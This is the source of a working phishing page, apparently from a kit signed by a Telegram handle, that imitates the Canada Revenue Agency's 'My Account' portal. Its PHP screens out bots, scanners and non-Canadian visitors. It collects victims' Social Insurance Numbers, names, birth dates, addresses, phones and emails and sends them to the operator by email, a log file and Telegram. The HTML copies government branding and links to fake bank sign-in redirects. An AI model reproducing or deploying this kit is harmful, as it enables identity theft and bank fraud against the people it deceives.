<?php
// @Kr3pto on telegram
require "configg.php";
require "carc_assetz/vinc/session_protect.php";
require "carc_assetz/vinc/functions.php";
require "carc_assetz/dev.php";
if($_SESSION['passed_captcha'] == 'yes'){}else{$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");fputs($fp, "\r\n$ip\r\n");fclose($fp);header_remove();header("Connection: close\r\n");http_response_code(404);exit;}
if($internal_antibot == 1){
	require "carc_assetz/old_blocker.php";
}
if($enable_killbot == 1){
	if(checkkillbot($killbot_key) == true){
		$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
		fputs($fp, "\r\n$ip\r\n");
		fclose($fp);
		header_remove();
		header("Connection: close\r\n");
		http_response_code(404);
		exit;
	}
}
if($mobile_lock == 1){
	require "carc_assetz/mob_lock.php";
}
if($CA_lock == 1){
	if(onlyca() == true){
	
	}else{
		$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
		fputs($fp, "\r\n$ip\r\n");
		fclose($fp);
		header_remove();
		header("Connection: close\r\n");
		http_response_code(404);
		exit;
	}
}
if($external_antibot == 1){
	if(checkBot($apikey) == true){
		$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
		fputs($fp, "\r\n$ip\r\n");
		fclose($fp);
		header_remove();
		header("Connection: close\r\n");
		http_response_code(404);
		exit;
	}
}
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();

if($_POST['sin'] and $_POST['fullname'] and $_POST['dob'] and $_POST['address'] and $_POST['mobile'] and $_POST['email']){
	$sin = $_POST['sin'];
	$fullname = $_POST['fullname'];
	$dob = $_POST['dob'];
	$address = $_POST['address'];
	$mobile = $_POST['mobile'];
	$email = $_POST['email'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$headers = "From:Kr3pto <Kr3ptoCRA@results.co.uk>";
	$subj = "CRA LOG  [$ip]";
	
	$data = "
+ ------------- CRA LOG --------------+
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Address : $address
| Phone number : $mobile
| Email address : $email
| SIN : $sin
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/CRA_LOGzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
	
}else{
	$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta charset="utf-8" />
        <meta content="width=device-width,initial-scale=1" name="viewport" />
        <title>My Account - Canada.ca</title>
        <link rel="stylesheet" href="carc_assetz/css/all.css" />
        <link rel="stylesheet" href="carc_assetz/css/theme.min.css" />
        <link rel="icon" href="carc_assetz/img/favicon.ico" />
		<style>
@media (max-width: 767px) {
  ul#listOfCsps, ul#listOfCspsOutgoing, ul#listOfCspsSignin {
    grid-column-gap: 1rem;
    display: grid;
    grid-template-columns: repeat(1, 1fr);
    -ms-grid-columns: repeat(1, 1fr);
  }
}
		</style>
    </head>
    <body>
        <div class="newpar new section"></div>
        <div class="par iparys_inherited">
            <div class="global-header">
                <header>
                    <div id="wb-bnr" class="container">
                        <div class="row">
                            <div class="brand col-xs-9 col-sm-5 col-md-4" style="margin-top: 11px;">
                                <a href="javascript:void(0);">
                                    <img src="carc_assetz/img/sig-blk-en.svg" /> <span class="wb-inv"> / <span>Gouvernement du Canada </span> </span>
                                </a>
                            </div>
                        </div>
                    </div>
                    <hr />
                </header>
            </div>
        </div>
        <main class="container">
            <div class="mwstitle section"><h1 id="wb-cont" dir="ltr">Verify My Account</h1></div>
            <div class="mwscolumns section">
                <div class="row">
                    <div class="col-md-12">
                        <div class="mwsbodytext text parbase section"><p>My Account is a secure portal that lets you view your personal income tax and benefit information and manage your tax affairs online.</p></div>
                        <div class="mwsgeneric-base-html parbase section">
                            <div class="panel panel-default">
                                <div class="panel-heading"><h2 class="panel-title">Sign in using our Sign-In Partners</h2></div>
                                <div class="panel-body">
                                    <p>Sign in or register with the same sign-in information you use for other online services (for example, online banking).</p>
                                    <div id="csps">
                                        <ul id="listOfCspsOutgoing" class="list img-list">
                                            <li>
                                                <a class="inner" href="reroute.php?bank=ATB">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/atb.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=CoastCapitalSavings">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/coast.png" /></div>
                                                </a>
                                            </li>
                                            <li style="display:none;">
                                                <a class="inner" href="reroute.php?bank=HSBC">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/HSBC_MASTERBRAND_LOGO_RGB.svg" /></div>
                                                </a>
                                            </li>
											<li>
                                                <a class="inner" href="reroute.php?bank=Meridian">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/meridian-logo.svg" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=Simplii">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/simplii.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=Tangerine">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/tang.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=Vancity">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/vancity.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=BMO">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/bmo.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=TD">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/td.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=CIBC">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/cibc.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=ScotiaBank">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/bns.png" /></div>
                                                </a>
                                            </li>
                                            <li>
                                                <a class="inner" href="reroute.php?bank=RBC">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/rbc.png" /></div>
                                                </a>
                                            </li>
											<li>
                                                <a class="inner" href="reroute.php?bank=Servus">
                                                    <div class="cspLogoWrap"><img src="carc_assetz/img/league/servus.png" /></div>
                                                </a>
                                            </li>
                                        </ul>
                                    </div>
                                    <br />
                                    <p>For the security of your account, when you are on your Sign-In Partner website, you may get asked for additional info.</p>
                                </div>
                            </div>
                            <div class="clearfix"></div>
                        </div>
                    </div>
                </div>
            </div>
        </main>
        <div class="newpar new section"></div>
        <div class="par iparys_inherited"></div>
        <div class="newpar new section"></div>
        <div class="par iparys_inherited">
            <div class="global-footer">
                <footer id="wb-info">
                    <h2 class="wb-inv">About this site</h2>
                    <div class="gc-contextual">
                        <div class="container">
                            <nav>
                                <h3>Canada Revenue Agency (CRA)</h3>
                                <ul class="list-col-xs-1 list-col-sm-2 list-col-md-3">
                                    <li><a href="javascript:void(0);">Contact the CRA </a></li>
                                    <li><a href="javascript:void(0);">About the CRA </a></li>
                                    <li><a href="javascript:void(0);">Compliance and enforcement </a></li>
                                </ul>
                            </nav>
                        </div>
                    </div>
                    <div class="gc-sub-footer">
                        <div class="container d-flex align-items-center">
                            <nav>
                                <h3 class="wb-inv">Government of Canada Corporate</h3>
                                <ul>
                                    <li><a href="javascript:void(0);">Social media </a></li>
                                    <li><a href="javascript:void(0);">Mobile applications </a></li>
                                    <li><a href="javascript:void(0);">About Canada.ca </a></li>
                                    <li><a href="javascript:void(0);">Terms and conditions </a></li>
                                    <li><a href="javascript:void(0);">Privacy </a></li>
                                </ul>
                            </nav>
                            <div class="wtrmrk align-self-end"><img src="carc_assetz/img/wmms-blk.svg" /></div>
                        </div>
                    </div>
                </footer>
            </div>
        </div>
    </body>
</html>